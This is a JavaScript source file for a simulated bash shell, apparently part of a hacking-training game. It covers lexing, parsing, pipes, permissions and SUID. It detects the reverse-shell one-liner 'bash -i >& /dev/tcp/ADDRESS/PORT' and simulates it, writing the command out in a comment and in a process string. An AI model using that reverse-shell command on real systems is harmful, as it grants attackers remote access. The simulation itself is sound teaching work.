import { norm, basename } from './fs.js';
import { COMMANDS } from './commands.js';
import { c, strip } from './util.js';
import { specimenOf, runSpecimen } from './malware.js';

export class ShErr extends Error {
  constructor(m, code = 1) {
    super(m);
    this.code = code;
  }
}

/* ---- lexer: keeps track of quoting so expansion behaves like bash ---- */
export function lex(line) {
  const toks = [];
  let i = 0,
    w = null;
  const push = () => {
    if (w) {
      toks.push({ w });
      w = null;
    }
  };
  const add = (t, q) => {
    w ??= [];
    const l = w[w.length - 1];
    if (l && l.q === q) l.t += t;
    else w.push({ t, q });
  };
  while (i < line.length) {
    const ch = line[i];
    if (/\s/.test(ch)) {
      push();
      if (ch === '\n') toks.push({ op: ';' });
      i++;
      continue;
    }
    if (ch === '#' && !w) {
      while (i < line.length && line[i] !== '\n') i++;
      continue;
    }
    if (ch === "'") {
      const e = line.indexOf("'", i + 1);
      if (e < 0) throw new ShErr("unexpected EOF while looking for matching `''");
      add(line.slice(i + 1, e), 's');
      i = e + 1;
      continue;
    }
    if (ch === '"') {
      let s = '';
      i++;
      while (i < line.length && line[i] !== '"') {
        if (line[i] === '\\' && /["\\$`]/.test(line[i + 1] || '')) {
          if (line[i + 1] === '$') {
            add(s, 'd');
            s = '';
            add('$', 's');
          } else s += line[i + 1];
          i += 2;
        } else s += line[i++];
      }
      if (i >= line.length) throw new ShErr('unexpected EOF while looking for matching `"\'');
      add(s, 'd');
      i++;
      continue;
    }
    if (ch === '\\') {
      if (line[i + 1] === '\n') {
        i += 2;
        continue;
      }
      add(line[i + 1] ?? '', 's');
      i += 2;
      continue;
    }
    if (ch === '$' && line[i + 1] === '(') {
      let d = 1,
        j = i + 2;
      while (j < line.length && d) {
        if (line[j] === '(') d++;
        if (line[j] === ')') d--;
        j++;
      }
      add(line.slice(i, j), '');
      i = j;
      continue;
    }
    const m = line.slice(i).match(/^(2>&1|2>>|2>|>&2|>&|&>|>>|>|<|\|\||&&|\||;|&)/);
    if (m && !(m[1][0] === '2' && w)) {
      push();
      toks.push({ op: m[1] });
      i += m[1].length;
      continue;
    }
    add(ch, '');
    i++;
  }
  push();
  return toks;
}
function parse(line) {
  const list = [];
  let pipe = [],
    cmd = { words: [], redir: [] },
    join = ';';
  const endCmd = () => {
    if (cmd.words.length || cmd.redir.length) pipe.push(cmd);
    cmd = { words: [], redir: [] };
  };
  const endPipe = (op) => {
    endCmd();
    if (pipe.length) list.push({ pipe, join });
    else if (op !== ';') throw new ShErr(`syntax error near unexpected token \`${op}'`, 2);
    pipe = [];
    join = op === '&' ? ';' : op;
  };
  const T = lex(line);
  for (let i = 0; i < T.length; i++) {
    const t = T[i];
    if (t.w) {
      cmd.words.push(t.w);
      continue;
    }
    if (t.op === '|') {
      endCmd();
      if (!pipe.length) throw new ShErr("syntax error near unexpected token `|'", 2);
    } else if (['&&', '||', ';', '&'].includes(t.op)) endPipe(t.op);
    else if (t.op === '2>&1' || t.op === '>&2') cmd.redir.push({ op: t.op });
    else {
      const n = T[++i];
      if (!n?.w) throw new ShErr("syntax error near unexpected token `newline'", 2);
      cmd.redir.push({ op: t.op, w: n.w });
    }
  }
  endPipe(';');
  return list;
}

export class Shell {
  constructor(world, host, user, o = {}) {
    this.w = world;
    this.quiet = o.quiet;
    this.onTyped = o.onTyped; // for a shell nobody sits at: gets each command instead of the world's events
    this.frames = [];
    this.hist = [];
    this.last = 0;
    this.push(host, user, { cwd: o.cwd, env: o.env, via: o.via });
  }
  push(h, user, o = {}) {
    const u = h.users[user];
    const cwd = o.cwd || (h.fs.get(u.home) ? u.home : '/');
    this.frames.push({
      h,
      u,
      env: { HOME: u.home, USER: user, SHELL: '/bin/bash', PATH: '/usr/local/bin:/usr/bin:/bin', ...(o.env || {}) },
      cwd,
    });
    const { env, ...rest } = o;
    void env;
    Object.assign(this.f, rest, { cwd });
  }
  get f() {
    return this.frames[this.frames.length - 1];
  }
  get ps1() {
    const f = this.f;
    const d =
      f.cwd === f.u.home
        ? '~'
        : f.cwd.startsWith(f.u.home + '/') && f.u.home !== '/'
          ? '~' + f.cwd.slice(f.u.home.length)
          : f.cwd;
    return { user: f.u.name, host: f.h.name, dir: d, root: f.u.uid === 0 };
  }
  path(p) {
    return norm(p, this.f.cwd, this.f.u.home);
  }
  checkAlive(out) {
    while (
      this.frames.length > 1 &&
      this.f.pid &&
      (!this.f.h.procs.some((p) => p.pid === this.f.pid) || this.f.h.isolated)
    ) {
      const f = this.frames.pop();
      out(c.red(`Connection to ${f.h.name} closed by remote host.\n`));
      this.last = 255;
      return false;
    }
    return true;
  }
  async expand(words, io) {
    const out = [];
    for (const parts of words) {
      let s = '',
        glob = false,
        quoted = false,
        split = null;
      for (const p of parts) {
        let t = p.t;
        if (p.q) quoted = true;
        if (p.q !== 's') {
          if (!p.q && !s && (t === '~' || t.startsWith('~/'))) t = this.f.u.home + t.slice(1);
          for (let m; (m = t.match(/\$\(([^()]*(?:\([^()]*\))?[^()]*)\)|`([^`]+)`/));) {
            const r = await this.sub(m[1] ?? m[2], io);
            const v = r.replace(/\n+$/, '').replace(/\$/g, '\u0001');
            t = t.slice(0, m.index) + v + t.slice(m.index + m[0].length);
            if (!p.q) split = true;
          }
          t = t
            .replace(/\$(\?|\$|\w+|\{\w+\})/g, (_, n) => {
              n = n.replace(/[{}]/g, '');
              return n === '?' ? this.last : n === '$' ? 4242 : n === 'PWD' ? this.f.cwd : (this.f.env[n] ?? '');
            })
            .replace(/\u0001/g, '$');
          if (!p.q && /[*?]/.test(t)) glob = true;
        }
        s += t;
      }
      if (split && !quoted) {
        out.push(...s.split(/\s+/).filter(Boolean));
        continue;
      }
      if (glob) {
        const g = this.glob(s);
        if (g.length) {
          out.push(...g);
          continue;
        }
      }
      if (s || quoted) out.push(s);
    }
    return out;
  }
  async sub(cmd, io) {
    let o = '';
    await this.exec(cmd, { ...io, out: (s) => (o += s), nested: true });
    return strip(o);
  }
  glob(pat) {
    const abs = this.path(pat),
      segs = abs.split('/').filter(Boolean);
    let cur = ['/'];
    for (const s of segs) {
      const re = new RegExp(
        '^' +
          s
            .replace(/[.+^${}()|[\]\\]/g, '\\$&')
            .replace(/\*/g, '.*')
            .replace(/\?/g, '.') +
          '$',
      );
      cur = cur.flatMap((d) =>
        /[*?]/.test(s)
          ? this.f.h.fs
              .list(d)
              .filter((n) => re.test(n) && (s[0] === '.' || n[0] !== '.'))
              .map((n) => (d === '/' ? '' : d) + '/' + n)
          : this.f.h.fs.get((d === '/' ? '' : d) + '/' + s)
            ? [(d === '/' ? '' : d) + '/' + s]
            : [],
      );
    }
    if (pat.startsWith('/')) return cur;
    const base = this.f.cwd === '/' ? '/' : this.f.cwd + '/';
    return cur.map((p) => (p.startsWith(base) ? p.slice(base.length) : p));
  }
  async exec(line, io) {
    const top = !io.nested && !this.quiet;
    const at = this.f;
    let cap = '';
    const o = {
      ...io,
      out: (s) => {
        s = String(s);
        if (cap.length < 60000) cap += s;
        if (rec) rec.out = cap;
        io.out(s);
      },
    };
    /* what is typed, with the answers to questions such as a password. It is filled in while the command runs. */
    const rec =
      top && line.trim()
        ? { line: line.trim(), host: at.h.name, user: at.u.name, sh: this, typed: [], out: '', code: null, now: null }
        : null;
    if (rec) {
      if (io.prompt)
        o.prompt = async (...a) => {
          const v = await io.prompt(...a);
          rec.typed.push(v);
          return v;
        };
      if (this.onTyped) this.onTyped(rec);
      else this.w.emit('typed', { cmd: rec });
    }
    try {
      if (!this.checkAlive(o.out)) return this.last;
      if (/^\s*(for|while|until|if|case|function)\s/.test(line))
        throw new ShErr(
          'loops and conditionals are not part of this simulated shell. Pipes, &&, ||, ; and $( ) work.',
          2,
        );
      for (const { pipe, join } of parse(line)) {
        if ((join === '&&' && this.last !== 0) || (join === '||' && this.last === 0)) continue;
        this.last = await this.pipe(pipe, 0, null, o);
      }
    } catch (e) {
      if (e.name === 'AbortError') {
        o.out('^C\n');
        this.last = 130;
      } else if (e instanceof ShErr) {
        o.out(`bash: ${e.message}\n`);
        this.last = e.code;
      } else {
        o.out(`bash: internal error: ${e.message}\n`);
        console.error(e);
        this.last = 1;
      }
    }
    if (rec) {
      rec.code = this.last;
      rec.now = { host: this.f.h.name, user: this.f.u.name };
      if (!this.onTyped)
        this.w.emit('cmd', {
          line: rec.line,
          host: rec.host,
          user: rec.user,
          out: strip(cap),
          code: this.last,
          cwd: this.f.cwd,
          now: rec.now,
        });
    }
    return this.last;
  }
  async pipe(cmds, i, stdin, io) {
    const cmd = cmds[i],
      last = i === cmds.length - 1;
    const words = await this.expand(cmd.words, io);
    let outTo = null,
      app = false,
      errNull = false,
      errOut = false;
    for (const r of cmd.redir) {
      if (r.op === '2>&1') {
        errOut = true;
        continue;
      }
      if (r.op === '>&2') continue;
      const [f] = await this.expand([r.w], io);
      /* the classic bash reverse shell: bash -i >& /dev/tcp/ADDRESS/PORT */
      const rs = f?.match(/^\/dev\/tcp\/([\w.-]+)\/(\d+)$/);
      if (rs && /^(ba|da)?sh$/.test(basename(words[0] || ''))) return this.reverse(rs[1], +rs[2], io);
      if (r.op === '<') {
        const p = this.path(f);
        this.need(p, 'r', f);
        stdin = this.f.h.fs.read(p);
      } else if (r.op.startsWith('2')) errNull = true;
      else {
        if (r.op === '&>' || r.op === '>&') errOut = true;
        outTo = f;
        app = r.op === '>>';
      }
    }
    if (outTo && outTo !== '/dev/null') {
      const p = this.path(outTo);
      if (!this.f.h.fs.canCreate(this.f.u, p))
        throw new ShErr(
          `${outTo}: ${this.f.h.fs.get(norm(p + '/..')) ? 'Permission denied' : 'No such file or directory'}`,
        );
      if (this.f.h.fs.get(p)?.type === 'd') throw new ShErr(`${outTo}: Is a directory`);
    }
    let buf = '',
      chain = Promise.resolve(),
      streamed = false;
    const live =
      !last &&
      !outTo &&
      !(/tcpdump|ping/.test(words[0]) && words.some((x) => /^-\w*[rc]$/.test(x))) &&
      ['tail', 'tcpdump', 'ping', 'journalctl'].includes(basename(words[0] || '')) &&
      words.some((x) => /^-\w*f$/.test(x) || /tcpdump|ping/.test(x));
    const fhost = this.f.h;
    const out = (s) => {
      s = String(s);
      if (outTo) buf += strip(s);
      else if (last) io.out(s);
      else if (live) {
        streamed = true;
        chain = chain.then(() => this.pipe(cmds, i + 1, s, io));
      } else buf += s;
    };
    const err = (s) => {
      if (errNull) return;
      if (errOut) out(s);
      else io.out(s);
    };
    let code;
    try {
      code = await this.call(words, { stdin, out, err, io, tty: last && !outTo });
    } finally {
      if (outTo && outTo !== '/dev/null') {
        const p = this.path(outTo);
        if (app && fhost.fs.get(p)) fhost.fs.append(p, buf);
        else fhost.fs.put(p, buf, fhost.fs.get(p) ? {} : { owner: this.f.u.name });
        this.w.emit('fs', { host: fhost.name, path: p });
        buf = '';
      }
    }
    await chain;
    return last || streamed ? code : this.pipe(cmds, i + 1, strip(buf), io);
  }
  need(p, m, shown) {
    const fs = this.f.h.fs,
      n = fs.get(p);
    if (!n) {
      if (!fs.can(this.f.u, norm(p + '/..'), 'x') && fs.get(norm(p + '/..')))
        throw new ShErr(`${shown}: Permission denied`);
      throw new ShErr(`${shown}: No such file or directory`);
    }
    if (!fs.can(this.f.u, p, m)) throw new ShErr(`${shown}: Permission denied`);
    return n;
  }
  /* run an already-expanded argv. asUser lets sudo and SUID programs change identity. */
  async call(words, x, asUser) {
    if (!words.length) return 0;
    let [name, ...args] = words;
    const asg = name.match(/^(\w+)=(.*)$/s);
    if (asg) {
      this.f.env[asg[1]] = asg[2];
      return words.length > 1 ? this.call(args, x, asUser) : 0;
    }
    const f = this.f,
      h = f.h;
    let u = asUser || f.u;
    const cmdName = basename(name);
    let def = COMMANDS[cmdName];
    if (!def?.builtin) {
      let p = name.includes('/')
        ? this.path(name)
        : ['/usr/local/bin/', '/usr/bin/', '/bin/'].map((d) => d + name).find((q) => h.fs.get(q));
      let node = p && h.fs.get(p);
      if (node && p === '/usr/bin/bash') node = h.fs.get('/bin/bash');
      if (!node) {
        x.err(name.includes('/') ? `bash: ${name}: No such file or directory\n` : `bash: ${name}: command not found\n`);
        return 127;
      }
      if (node.type === 'd') {
        x.err(`bash: ${name}: Is a directory\n`);
        return 126;
      }
      if (!h.fs.can(u, p, 'x')) {
        x.err(`bash: ${name}: Permission denied\n`);
        return 126;
      }
      if (!(node.mode & 0o111)) {
        x.err(`bash: ${name}: Permission denied\n`);
        return 126;
      } // root needs the x as well
      const bin = node.content.match(/^\x7fELF (\S+)/),
        spec = !bin && specimenOf(this.w, node.content);
      if (spec) def = { run: (ctx) => runSpecimen(ctx, spec, p) };
      else if (!bin) return this.script(node.content, args, x, u);
      else def = COMMANDS[bin[1]] || null;
      if (!def) {
        x.out(`${cmdName}: (simulated program, no output)\n`);
        return 0;
      }
      if (node.mode & 0o4000 && node.owner === 'root') u = Object.assign(Object.create(u), { suid: h.users.root });
    }
    const ctx = {
      ...x,
      sh: this,
      w: this.w,
      h,
      fs: h.fs,
      u,
      args,
      name: cmdName,
      signal: x.io.signal,
      tty: x.tty,
      sleep: (ms) => this.w.sleep(ms, x.io.signal),
      prompt: (t, hidden) => (x.io.prompt ? x.io.prompt(t, hidden) : null),
      path: (p) => norm(p, f.cwd, f.u.home),
      read: (p) => {
        const q = norm(p, f.cwd, f.u.home),
          n = h.fs.get(q);
        if (!n)
          throw new ShErr(
            `${cmdName}: ${p}: ${h.fs.can(u, norm(q + '/..'), 'x') || !h.fs.get(norm(q + '/..')) ? 'No such file or directory' : 'Permission denied'}`,
          );
        if (n.type === 'd') throw new ShErr(`${cmdName}: ${p}: Is a directory`);
        if (!h.fs.can(u, q, 'r')) throw new ShErr(`${cmdName}: ${p}: Permission denied`);
        return n.content;
      },
      write: (p, s, o) => {
        const q = norm(p, f.cwd, f.u.home);
        if (h.fs.get(q)?.type === 'd') throw new ShErr(`${cmdName}: ${p}: Is a directory`);
        if (!h.fs.canCreate(u, q))
          throw new ShErr(
            `${cmdName}: ${p}: ${h.fs.get(norm(q + '/..')) ? 'Permission denied' : 'No such file or directory'}`,
          );
        h.fs.put(q, s, h.fs.get(q) ? {} : { owner: u.name, group: u.name, ...o });
        this.w.emit('fs', { host: h.name, path: q });
      },
      root: () => {
        if (u.uid !== 0) throw new ShErr(`${cmdName}: Permission denied (you must be root; try sudo)`);
      },
      call: (a, as) => this.call(a, x, as || u),
      input: (files) => (files.length ? files.map((p) => ctx.read(p)).join('') : (x.stdin ?? '')),
    };
    try {
      return (await def.run(ctx)) || 0;
    } catch (e) {
      if (e instanceof ShErr) {
        x.err(e.message + '\n');
        return e.code;
      }
      if (e?.name === 'AbortError') throw e;
      console.error(e);
      x.err(`${cmdName}: these arguments do not fit together. See: man ${cmdName}\n`);
      return 2;
    }
  }
  async script(text, args, x, u) {
    /* a disk, a photo or a memory image is not a script. Reading a million bytes as commands would freeze the window. */
    if (/\0/.test(text.slice(0, 4096)) || text.length > 200000) {
      x.err('bash: cannot execute binary file: Exec format error\n');
      return 126;
    }
    const save = this.f.u;
    let code = 0;
    this.frames.push({ ...this.f, u, env: { ...this.f.env, ...Object.fromEntries(args.map((a, i) => [i + 1, a])) } });
    const depth = this.frames.length;
    try {
      for (const l of text.split('\n'))
        if (l.trim() && !l.startsWith('#')) {
          code = await this.exec(l, { ...x.io, out: x.out, nested: true });
          if (this.frames.length !== depth) return code;
        }
    } finally {
      if (this.frames.length === depth) this.frames.pop();
    }
    void save;
    return code;
  }
  async reverse(ip, port, io) {
    const dst = this.w.resolve(ip, this.f.h),
      l = this.w.listeners.get(`${dst}:${port}`);
    const srcIp = this.f.h.ips.find((i) => this.w.routable(i, dst));
    if (!l || l.http || !srcIp) {
      io.out(`bash: connect: Connection refused\n`);
      return 1;
    }
    this.w.pkt({ src: srcIp, dst, proto: 'TCP', sport: 40822, dport: port, info: `40822 → ${port} [SYN]`, data: '' });
    const p = this.f.h.proc(this.f.u.name, `bash -i >& /dev/tcp/${ip}/${port} 0>&1`);
    this.f.h.conns.push({ pid: p.pid, local: `${srcIp}:40822`, peer: `${dst}:${port}`, prog: 'bash' });
    this.w.log(this.f.h, 'proc', `audit: EXECVE ppid=nginx uid=${this.f.u.uid} a0="bash" a1="-i" dest=${dst}:${port}`, {
      type: 'revshell',
      sev: 'high',
      user: this.f.u.name,
      ip: dst,
    });
    l.accept({ h: this.f.h, user: this.f.u.name, cwd: this.f.cwd, src: srcIp, pid: p.pid });
    this.w.emit('revshell', { host: this.f.h.name, user: this.f.u.name });
    return 0;
  }
  complete(line) {
    const m = line.match(/(\S*)$/),
      word = m[1],
      first =
        !line.slice(0, m.index).trim() ||
        /[|;&]\s*$/.test(line.slice(0, m.index)) ||
        /\bsudo\s+$/.test(line.slice(0, m.index));
    let opts;
    if (first && !word.includes('/'))
      opts = [...Object.keys(COMMANDS).filter((k) => COMMANDS[k].builtin), ...this.f.h.fs.list('/usr/bin')]
        .filter((k) => k.startsWith(word))
        .map((k) => k + ' ');
    else {
      const k = word.lastIndexOf('/'),
        dir = k >= 0 ? word.slice(0, k + 1) : '',
        part = word.slice(k + 1),
        d = this.path(dir || '.');
      if (!this.f.h.fs.can(this.f.u, d, 'r')) return { word, opts: [] };
      opts = this.f.h.fs
        .list(d)
        .filter((n) => n.startsWith(part) && (part || n[0] !== '.'))
        .map((n) => dir + n + (this.f.h.fs.get((d === '/' ? '' : d) + '/' + n)?.type === 'd' ? '/' : ' '));
    }
    return { word, opts: [...new Set(opts)] };
  }
}
